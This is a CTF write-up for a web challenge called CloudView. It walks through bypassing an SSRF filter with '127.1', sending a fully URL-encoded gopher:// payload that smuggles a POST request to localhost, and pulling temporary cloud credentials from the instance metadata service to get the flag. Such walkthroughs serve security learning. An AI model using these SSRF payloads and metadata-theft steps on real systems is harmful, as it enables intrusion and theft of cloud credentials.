---
title: CloudView
categories:
  - 2026极客
  - Web
tags:
  - SSRF
  - gopher
  - 云元数据
  - 临时凭证
description: web 困难
abbrlink: b37a34c7
date: 2026-12-26 16:05:00
---

<!-- more -->

## 1. SSRF 读源码

- 注册账号登录，功能是输入网址获取图片，典型 SSRF 场景
- 直接请求本机地址被拦截，换 `127.1:80` 省略中间的 `0` 绕过，读到本机源码：

```php
<?php
header("Content-Type: text/html; charset=utf-8");
include('flag.php');

$a = $_POST['cmd'] ?? '';
if ($a === 'bigx') {
    echo $flag;
}

show_source(__FILE__);
```

- 代码要求 POST 且 `cmd=bigx` 才输出 `$flag`，但图片抓取只会发 GET，需要用 `gopher://` 自己构造 POST 请求

## 2. gopher 构造 POST 拿前半段

- `gopher://127.1:80/_` 后面接 URL 编码后的原始 HTTP 请求
- 请求体是 `cmd=bigx`，`Content-Length` 为 8：

```http
POST / HTTP/1.1
Host: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 8

cmd=bigx
```

- 把 `\r\n`、空格、斜杠等全部 URL 编码一次，完整 payload：

```text
gopher://127.1:80/_%50%4f%53%54%20%2f%20%48%54%54%50%2f%31%2e%31%0d%0a%48%6f%73%74%3a%20%31%32%37%2e%30%2e%30%2e%31%0d%0a%43%6f%6e%74%65%6e%74%2d%54%79%70%65%3a%20%61%70%70%6c%69%63%61%74%69%6f%6e%2f%78%2d%77%77%77%2d%66%6f%72%6d%2d%75%72%6c%65%6e%63%6f%64%65%64%0d%0a%43%6f%6e%74%65%6e%74%2d%4c%65%6e%67%74%68%3a%20%38%0d%0a%0d%0a%63%6d%64%3d%62%69%67%78
```

- 放进图片地址输入框后拿到前半段 flag：`SYC{38c81e8c-15b9-4b7b`
- **原理**
  - 服务端把 `gopher://` 当作普通 URL 发起请求
  - gopher 协议把 `_` 后的内容原样发给目标 TCP 端口，一次 SSRF 就能发出完整的 HTTP POST 报文

## 3. 云元数据与凭据交换

- 题目还给了一个云元数据访问路径，用它访问实例元数据里的角色列表，得到用户名 `oss-flag-role`
- 把用户名作为路由拼到元数据路径后继续访问，拿到一组临时凭证：

```json
{
  "AccessKeyId": "LTAI...",
  "AccessKeySecret": "...",
  "Code": "Success",
  "Expiration": "2030-12-31T23:59:59Z",
  "LastUpdated": "2024-01-01T00:00:00Z",
  "SecurityToken": "..."
}
```

- 回到主页面找到 `Credential Exchange`（凭据交换），填入 `AccessKeyId`、`AccessKeySecret`、`SecurityToken` 提交
- 返回后半段 flag：`-ad85-c8e3a796ae07}`

拿到 flag

`SYC{38c81e8c-15b9-4b7b-ad85-c8e3a796ae07}`
